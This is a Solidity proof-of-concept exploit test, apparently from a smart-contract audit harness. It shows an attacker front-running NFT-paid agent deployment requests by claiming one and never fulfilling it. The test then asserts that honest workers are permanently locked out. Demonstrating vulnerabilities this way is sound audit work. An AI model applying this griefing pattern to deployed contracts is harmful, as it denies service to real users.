// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_108_L07_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0x1111);
    address internal constant ATTACKER = address(0x2222);
    address internal constant HONEST_WORKER = address(0x3333);

    function _createNftAgent(address victim, uint256 tokenId, bytes32 pid)
        private
        returns (bytes32 requestID)
    {
        vm.prank(victim);
        requestID = blueprint.createAgentWithNFT(
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("front_run", 1);
        _impact("admin_action", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(VICTIM, 1);
        nft.mint(VICTIM, 2);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");

        bytes32 reqA = _createNftAgent(VICTIM, 1, projectA);
        bytes32 reqB = _createNftAgent(VICTIM, 2, projectB);

        // Honest worker can claim a fresh request before the attack.
        vm.prank(HONEST_WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectA, reqA)
        );
        assertTrue(okBefore, "honest worker could not claim before attack");

        // Attacker claims the second NFT-paid request and never fulfills it.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projectB, reqB);

        (, address claimedWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(claimedWorker, ATTACKER, "attacker did not claim request");

        // Honest worker can no longer claim the request: permanent DoS.
        vm.prank(HONEST_WORKER);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, reqB)
        );
        assertFalse(okAfter, "operation still works");
    }
}
